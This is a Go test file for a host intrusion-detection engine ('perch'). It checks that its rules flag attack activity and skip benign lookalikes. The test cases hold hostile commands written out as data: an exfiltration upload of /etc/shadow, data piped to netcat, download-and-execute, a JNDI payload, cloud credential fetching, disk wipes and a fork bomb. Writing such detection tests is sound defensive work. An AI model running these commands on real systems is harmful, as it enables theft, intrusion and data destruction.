package rules

import (
	"net/netip"
	"slices"
	"testing"
	"time"

	"github.com/perch/perch/internal/detect"
	"github.com/perch/perch/internal/event"
	"github.com/perch/perch/internal/proc"
)

// shipped loads every rule under rules/ into an engine.
func shipped(t *testing.T) *detect.Engine {
	t.Helper()
	set, err := Load([]string{"../../rules"})
	if err != nil {
		t.Fatal(err)
	}
	extra := make([]detect.Rule, len(set.Rules))
	for i, r := range set.Rules {
		extra[i] = r
	}
	return detect.NewEngine(proc.NewTable(), detect.Options{Dedup: time.Minute, NoBuiltin: true, Extra: extra})
}

func alerts(e *detect.Engine) map[string]bool {
	out := map[string]bool{}
	for {
		select {
		case a := <-e.Alerts():
			out[a.Rule.ID] = true
		default:
			return out
		}
	}
}

func ex(pid, ppid, uid uint32, file string, args ...string) *event.Exec {
	return exec(pid, ppid, uid, file, args...)
}

func fileEv(pid uint32, op, path string, flags int32) *event.File {
	return &event.File{Header: h(event.TypeFile, pid, 1, 0, "x"), Op: op, Path: path, Flags: flags}
}

func TestAttackRules(t *testing.T) {
	const wr = 0o1 | 0o100 // O_WRONLY|O_CREAT
	cases := []struct {
		rule   string
		events []event.Event
		absent bool
	}{
		{"PYTHON_INLINE_EXEC", []event.Event{ex(10, 1, 1000, "/usr/bin/python3", "python3", "-c", "import base64;exec(base64.b64decode('aWQ='))")}, false},
		{"PYTHON_INLINE_EXEC", []event.Event{ex(10, 1, 1000, "/usr/bin/python3", "python3", "-c", "print(1)")}, true},
		{"GTFOBINS_SHELL_ESCAPE", []event.Event{ex(10, 1, 1000, "/usr/bin/find", "find", ".", "-exec", "/bin/sh", "-p", ";", "-quit")}, false},
		{"PRIVILEGED_CONTAINER_START", []event.Event{ex(10, 1, 0, "/usr/bin/docker", "docker", "run", "--rm", "-v", "/:/host", "alpine")}, false},
		{"PRIVILEGED_CONTAINER_START", []event.Event{ex(10, 1, 0, "/usr/bin/docker", "docker", "run", "--rm", "alpine")}, true},
		{"EXEC_WITH_EMPTY_ARGV", []event.Event{ex(10, 1, 1000, "/usr/bin/pkexec")}, false},
		{"SETUID_BIT_SET_SYSCALL", []event.Event{&event.Syscall{Header: h(event.TypeSyscall, 10, 1, 1000, "chmod"), Name: "fchmodat", Args: [6]uint64{0, 0, 0o4755}}}, false},
		{"SETUID_BIT_SET_SYSCALL", []event.Event{&event.Syscall{Header: h(event.TypeSyscall, 10, 1, 1000, "chmod"), Name: "fchmodat", Args: [6]uint64{0, 0, 0o755}}}, true},
		{"PAM_MODULE_WRITE", []event.Event{fileEv(10, "open", "/lib/x86_64-linux-gnu/security/pam_unix.so", wr)}, false},
		{"UDEV_RULE_WRITE", []event.Event{fileEv(10, "open", "/etc/udev/rules.d/99-x.rules", wr)}, false},
		{"SYSTEM_LOG_TAMPERING", []event.Event{fileEv(10, "unlink", "/var/log/auth.log", 0)}, false},
		{"SYSTEM_LOG_TAMPERING", []event.Event{fileEv(10, "open", "/var/log/auth.log", 0o2001)}, true}, // O_APPEND write is normal logging
		{"SHELL_HISTORY_TAMPERING", []event.Event{&event.File{Header: h(event.TypeFile, 10, 1, 0, "ln"), Op: "symlink", Path: "/root/.bash_history", Path2: "/dev/null"}}, false},
		{"KERNEL_HELPER_PATH_WRITE", []event.Event{fileEv(10, "open", "/proc/sys/kernel/core_pattern", wr)}, false},
		{"PROC_MEM_WRITE", []event.Event{fileEv(10, "open", "/proc/1234/mem", 2)}, false},
		{"PROC_MEM_WRITE", []event.Event{fileEv(10, "open", "/proc/1234/oom_score_adj", 1)}, true},
		{"SECURITY_TOOL_STOPPED", []event.Event{ex(10, 1, 0, "/usr/bin/systemctl", "systemctl", "stop", "auditd")}, false},
		{"SECURITY_TOOL_STOPPED", []event.Event{ex(10, 1, 0, "/usr/bin/systemctl", "systemctl", "stop", "nginx")}, true},
		{"FIREWALL_DISABLED", []event.Event{ex(10, 1, 0, "/usr/sbin/iptables", "iptables", "-F")}, false},
		{"SYSTEM_NAME_WRONG_LOCATION", []event.Event{ex(10, 1, 0, "/tmp/.x/sshd", "sshd")}, false},
		{"SYSTEM_NAME_WRONG_LOCATION", []event.Event{ex(10, 1, 0, "/usr/sbin/sshd", "sshd", "-D")}, true},
		{"HIDDEN_DIR_EXEC_IN_TEMP", []event.Event{ex(10, 1, 1000, "/dev/shm/.cache/x", "x")}, false},
		{"REPEATED_SU_FAILURES", func() []event.Event {
			var evs []event.Event
			for i := range 5 {
				pid := uint32(100 + i)
				evs = append(evs, ex(pid, 1, 1000, "/usr/bin/su", "su", "-", "root"),
					&event.Exit{Header: h(event.TypeExit, pid, 1, 1000, "su"), ExitCode: 1})
			}
			return evs
		}(), false},
		{"REPEATED_SU_FAILURES", func() []event.Event {
			var evs []event.Event
			for i := range 5 {
				pid := uint32(200 + i)
				evs = append(evs, ex(pid, 1, 1000, "/usr/bin/su", "su", "-c", "false"),
					&event.Exit{Header: h(event.TypeExit, pid, 1, 1000, "su"), ExitCode: 1})
			}
			return evs
		}(), true},
		{"CLOUD_METADATA_CONNECT", []event.Event{
			ex(10, 1, 1000, "/usr/bin/curl", "curl", "http://169.254.169.254/latest/meta-data/"),
			&event.Net{Header: h(event.TypeNet, 10, 1, 1000, "curl"), Dir: event.NetConnect, Dst: netip.MustParseAddr("169.254.169.254"), DstPort: 80},
		}, false},
		{"CLOUD_METADATA_CREDENTIALS", []event.Event{ex(10, 1, 1000, "/usr/bin/curl", "curl", "http://169.254.169.254/latest/meta-data/iam/security-credentials/role")}, false},
		{"NETWORK_SCANNER", []event.Event{ex(10, 1, 1000, "/usr/bin/nmap", "nmap", "-sS", "10.0.0.0/24")}, false},
		{"PRIVESC_ENUMERATION_SCRIPT", []event.Event{ex(10, 1, 1000, "/bin/sh", "sh", "./linpeas.sh")}, false},
		{"SUID_BINARY_SEARCH", []event.Event{ex(10, 1, 1000, "/usr/bin/find", "find", "/", "-perm", "-4000", "-type", "f")}, false},
		{"EXTERNAL_IP_LOOKUP", []event.Event{ex(10, 1, 1000, "/usr/bin/curl", "curl", "-s", "ifconfig.me")}, false},
		{"TUNNELING_TOOL", []event.Event{ex(10, 1, 1000, "/tmp/chisel", "chisel", "client", "1.2.3.4:8000", "R:socks")}, false},
		{"SSH_PORT_FORWARD_TUNNEL", []event.Event{ex(10, 1, 1000, "/usr/bin/ssh", "ssh", "-fN", "-R", "8080:localhost:22", "user@host")}, false},
		{"DOWNLOAD_TO_TEMP_AND_EXECUTE", []event.Event{ex(10, 1, 1000, "/bin/sh", "sh", "-c", "curl -s http://x/a -o /tmp/a && chmod +x /tmp/a && /tmp/a")}, false},
		{"CURL_WGET_FILE_UPLOAD", []event.Event{ex(10, 1, 1000, "/usr/bin/curl", "curl", "-F", "f=@/etc/shadow", "http://x/")}, false},
		{"DATA_PIPED_TO_NETCAT", []event.Event{ex(10, 1, 1000, "/bin/sh", "sh", "-c", "tar czf - /etc | nc 10.0.0.1 9000")}, false},
		{"DISK_WIPE", []event.Event{ex(10, 1, 0, "/usr/bin/dd", "dd", "if=/dev/zero", "of=/dev/sda", "bs=1M")}, false},
		{"DISK_WIPE", []event.Event{ex(10, 1, 0, "/usr/bin/dd", "dd", "if=/dev/zero", "of=/tmp/img", "bs=1M")}, true},
		{"MASS_DATA_DESTRUCTION", []event.Event{ex(10, 1, 0, "/usr/bin/rm", "rm", "-rf", "--no-preserve-root", "/")}, false},
		{"MASS_DATA_DESTRUCTION", []event.Event{ex(10, 1, 0, "/usr/bin/rm", "rm", "-rf", "/tmp/build")}, true},
		{"CRYPTOMINER_EXECUTED", []event.Event{ex(10, 1, 1000, "/tmp/x", "x", "-o", "stratum+tcp://pool:3333", "-u", "w")}, false},
		{"FORK_BOMB", []event.Event{ex(10, 1, 1000, "/bin/bash", "bash", "-c", ":(){ :|:& };:")}, false},
		{"JAVA_JNDI_EXPLOIT_PATTERN", []event.Event{ex(10, 1, 1000, "/usr/bin/curl", "curl", "-H", "X-Api: ${jndi:ldap://evil/a}", "http://t")}, false},
		{"SERVER_SPAWNS_DOWNLOADER", []event.Event{
			ex(20, 1, 33, "/usr/bin/java", "java", "-jar", "app.jar"),
			ex(21, 20, 33, "/usr/bin/curl", "curl", "http://evil/x"),
		}, false},
		{"DATABASE_SPAWNS_PROCESS", []event.Event{
			ex(30, 1, 120, "/usr/lib/postgresql/16/bin/postgres", "postgres"),
			ex(31, 30, 120, "/usr/bin/id", "id"),
		}, false},
		{"SHELL_FROM_PACKAGE_INSTALL", []event.Event{
			ex(40, 1, 1000, "/usr/bin/npm", "npm", "install"),
			ex(41, 40, 1000, "/bin/sh", "sh", "-c", "node install.js"),
			ex(42, 41, 1000, "/usr/bin/curl", "curl", "http://evil/p"),
		}, false},
		{"SSH_LOGIN_AS_SERVICE_ACCOUNT", []event.Event{
			ex(50, 1, 0, "/usr/sbin/sshd", "sshd"),
			ex(51, 50, 33, "/bin/bash", "-bash"),
		}, false},
		// C1 — direct kernel-module load via syscall.
		{"KERNEL_MODULE_LOADED_SYSCALL", []event.Event{&event.Syscall{Header: h(event.TypeSyscall, 10, 1, 0, "evil"), Name: "init_module"}}, false},
		{"KERNEL_MODULE_LOADED_SYSCALL", []event.Event{&event.Syscall{Header: h(event.TypeSyscall, 10, 1, 0, "systemd-udevd"), Name: "finit_module"}}, true},
		// C2 — foreign bpf(BPF_PROG_LOAD).
		{"BPF_PROG_LOAD_SYSCALL", []event.Event{&event.Syscall{Header: h(event.TypeSyscall, 10, 1, 0, "evil"), Name: "bpf", Args: [6]uint64{5}}}, false},
		{"BPF_PROG_LOAD_SYSCALL", []event.Event{&event.Syscall{Header: h(event.TypeSyscall, 10, 1, 0, "perch"), Name: "bpf", Args: [6]uint64{5}}}, true},
		{"BPF_PROG_LOAD_SYSCALL", []event.Event{&event.Syscall{Header: h(event.TypeSyscall, 10, 1, 0, "evil"), Name: "bpf", Args: [6]uint64{2}}}, true},
	}
	for _, tc := range cases {
		e := shipped(t)
		for _, ev := range tc.events {
			e.Handle(ev)
		}
		got := alerts(e)
		if got[tc.rule] == tc.absent {
			t.Errorf("%s: fired=%v, want %v (all alerts: %v)", tc.rule, got[tc.rule], !tc.absent, got)
		}
	}
}

// File rules only see events under their own paths, even though the kernel
// filter is shared by all rules.
func TestFileRuleScope(t *testing.T) {
	e := shipped(t)
	const wr = 0o1 | 0o100
	e.Handle(fileEv(10, "open", "/opt/perch/rules/impact.yml", wr))
	e.Handle(fileEv(11, "open", "/etc/passwd", wr))
	got := alerts(e)
	for id := range got {
		t.Errorf("unrelated write fired %s", id)
	}
	e.Handle(fileEv(12, "open", "/home/alice/.config/google-chrome/Default/Extensions/abc/manifest.json", wr))
	if !alerts(e)["BROWSER_EXTENSION_SIDELOADED"] {
		t.Error("glob path scope did not match")
	}
}

func TestRuleTelemetryRequirements(t *testing.T) {
	set, err := Load([]string{"../../rules"})
	if err != nil {
		t.Fatal(err)
	}
	want := map[string]bool{"/boot/": false, "/proc/": false, "/var/log/": false}
	for _, p := range set.Paths {
		if _, ok := want[p.Prefix]; ok {
			want[p.Prefix] = true
		}
	}
	for p, ok := range want {
		if !ok {
			t.Errorf("path %s requested by rules is missing from the set", p)
		}
	}
	if !slices.Contains(set.Syscalls, "fchmodat") {
		t.Errorf("syscalls: %v", set.Syscalls)
	}
}
